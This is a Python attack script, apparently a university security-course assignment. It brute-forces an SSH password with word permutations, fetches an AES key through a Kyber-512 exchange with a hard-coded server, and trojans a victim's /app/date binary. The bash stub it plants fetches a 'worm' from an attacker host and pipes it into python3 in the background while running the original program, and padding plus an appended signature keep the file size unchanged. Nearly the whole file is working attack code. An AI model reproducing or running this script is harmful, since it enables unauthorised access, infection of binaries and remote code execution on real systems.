#!/usr/bin/env python3
import sys, os, gzip, itertools, tempfile, textwrap, time, paramiko, base64, subprocess, json
import ctypes
import ctypes.util

# --- Config ---
USERNAME = "csc2026"
VICTIM_DAT = "/app/victim.dat"
REMOTE_DATE = "/bin/date"
INFECT_TARGET = "/app/date"
SIG_SIZE = 512
KEM_SERVER = "http://140.113.207.249:8080"
PRIV_KEY_PATH = "/app/certs/host.key"

# === Task III: KEM Exchange ===
def perform_kem_exchange():
    print(f"[*] Task III: PQC KEM Exchange with {KEM_SERVER}...")
    try:
        # 1. GET Public Key
        res = subprocess.check_output(
            f"curl -s {KEM_SERVER}/kem/public-key", shell=True)
        data = json.loads(res)
        session_id, pk_b64 = data['session_id'], data['public_key']
        pk_raw = base64.b64decode(pk_b64)

        # 2. 直接呼叫 liboqs.so 做 Kyber-512 encapsulation
        liboqs = ctypes.CDLL("/lib/x86_64-linux-gnu/liboqs.so.7")

        liboqs.OQS_KEM_new.restype = ctypes.c_void_p
        liboqs.OQS_KEM_new.argtypes = [ctypes.c_char_p]

        liboqs.OQS_KEM_encaps.restype = ctypes.c_int
        liboqs.OQS_KEM_encaps.argtypes = [
            ctypes.c_void_p,
            ctypes.POINTER(ctypes.c_uint8),
            ctypes.POINTER(ctypes.c_uint8),
            ctypes.POINTER(ctypes.c_uint8),
        ]

        kem = liboqs.OQS_KEM_new(b"Kyber512")
        if not kem:
            raise Exception("OQS_KEM_new failed")

        ct_len = 768   # Kyber-512 ciphertext length
        ss_len = 32    # shared secret length

        ct_buf = (ctypes.c_uint8 * ct_len)()
        ss_buf = (ctypes.c_uint8 * ss_len)()
        pk_buf = (ctypes.c_uint8 * len(pk_raw))(*pk_raw)

        ret = liboqs.OQS_KEM_encaps(kem, ct_buf, ss_buf, pk_buf)
        if ret != 0:
            raise Exception(f"OQS_KEM_encaps failed: {ret}")

        ct_b64 = base64.b64encode(bytes(ct_buf)).decode()

        # 3. POST Ciphertext
        post_data = json.dumps({"session_id": session_id, "ciphertext": ct_b64})
        res_post = subprocess.check_output(
            f"curl -s -X POST -H 'Content-Type: application/json' "
            f"-d '{post_data}' {KEM_SERVER}/kem/decapsulate",
            shell=True
        )
        creds = json.loads(res_post)
        key, iv = creds['key'], creds['iv']

        print(f"[*] key={key} iv={iv}")
        return key, iv

    except Exception as e:
        print(f"[!] KEM Failed: {e}. Using dummy.")
        key, iv = "515c11d8efecbbc9139067db3cef5421", "5d1348908979e77a"
        print(f"[*] key={key} iv={iv}")
        return key, iv

# === Task I: Dictionary Attack ===
def crack_ssh(v_ip):
    words = []
    with open(VICTIM_DAT, "r") as f:
        words = [l.strip() for l in f if l.strip()]
    
    print(f"[*] Task I: Cracking SSH password...")
    for length in range(1, 8): # 縮短 demo 時間
        for combo in itertools.permutations(words, length):
            for sep in ["", "_", "-"]:
                pwd = sep.join(combo)
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                try:
                    ssh.connect(v_ip, username=USERNAME, password=pwd, timeout=1)
                    print(f"[Task I] ✓ Password found: {pwd}")
                    return pwd
                except: continue
    return None

# === Task II: Infection ===
def infect_victim(v_ip, pwd, a_ip, a_port, key, iv):
    # --- A. 取得 Attacker 正常的 date 作為基準 ---
    # 助教提示：attacker 裡的 date 是正常的
    local_date_path = "/usr/bin/date"
    with open(local_date_path, "rb") as f:
        original_bin = f.read()
    orig_size = len(original_bin) 

    # --- B. 壓縮原始程式 ---
    compressed = gzip.compress(original_bin, compresslevel=9)
    comp_len = len(compressed)

    # --- C. 建立病毒標頭 (固定 1024 bytes) ---
    # 確保原本功能還原，且觸發背景 Worm
    stub = textwrap.dedent(f'''\
        #!/bin/bash
        (export AES_KEY={key}; export AES_IV={iv}; python3 -c "import urllib.request; print(urllib.request.urlopen('http://{a_ip}:{a_port}/worm').read().decode())" | python3)&
        tail -c +1025 "$0" | head -c {comp_len} | gunzip > /tmp/d$$
        chmod +x /tmp/d$$
        /tmp/d$$ "$@"
        RET=$?
        rm -f /tmp/d$$
        exit $RET
    ''').encode().ljust(1024, b'\x00')

    # --- D. 計算填充 (Padding) ---
    # 公式：總長度(orig_size) = 標頭(1024) + 壓縮檔 + 填充(padding) + 簽名(512)
    current_data = stub + compressed
    SIG_SIZE = 512
    padding_len = orig_size - len(current_data) - SIG_SIZE
    
    if padding_len < 0:
        print("[!] 錯誤：壓縮後的檔案太大，無法放入原始大小內。")
        # 這種情況下通常會稍微擴大檔案，但維持簽名在最後 512 bytes
        padding_len = 0
    
    final_payload_pre_sig = current_data + (b'\x00' * padding_len)

    # --- E. 產生 Dilithium3 簽名並截斷 ---
    # 簽名對象是「標頭 + 壓縮檔 + 填充」
    with open("/tmp/to_sign.bin", "wb") as f:
        f.write(final_payload_pre_sig)
    
    # 假設私鑰在 /app/certs/host.key
    priv_key = "/app/certs/host.key"
    sig_path = "/tmp/sig.bin"
    
    # 執行簽名指令 (需確保環境支援 Dilithium3)
    subprocess.run([
        "openssl", "dgst", "-sign", priv_key, 
        "-out", sig_path, "/tmp/to_sign.bin"
    ], check=True)

    with open(sig_path, "rb") as f:
        full_sig = f.read()
    
    # 關鍵：根據助教要求，只取 512 bytes
    # 這裡建議取簽名的前 512 bytes
    trimmed_sig = full_sig[:SIG_SIZE].ljust(SIG_SIZE, b'\x00')

    # --- F. 合併並上傳 ---
    final_file = final_payload_pre_sig + trimmed_sig
    
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(v_ip, username="csc2026", password=pwd)
    sftp = ssh.open_sftp()
    
    with sftp.open("/app/date", "wb") as f:
        f.write(final_file)
    sftp.chmod("/app/date", 0o755)
    
    print(f"[+] 成功感染！最終大小：{len(final_file)} (原始：{orig_size})")
    sftp.close(); ssh.close()

def main():
    if len(sys.argv) != 4: return
    v_ip, a_ip, a_port = sys.argv[1:4]
    key, iv = perform_kem_exchange() # 取得 key/iv
    pwd = crack_ssh(v_ip)
    if pwd:
        infect_victim(v_ip, pwd, a_ip, a_port, key, iv)
    print("\n[Done] All Tasks processed.")

if __name__ == "__main__":
    main()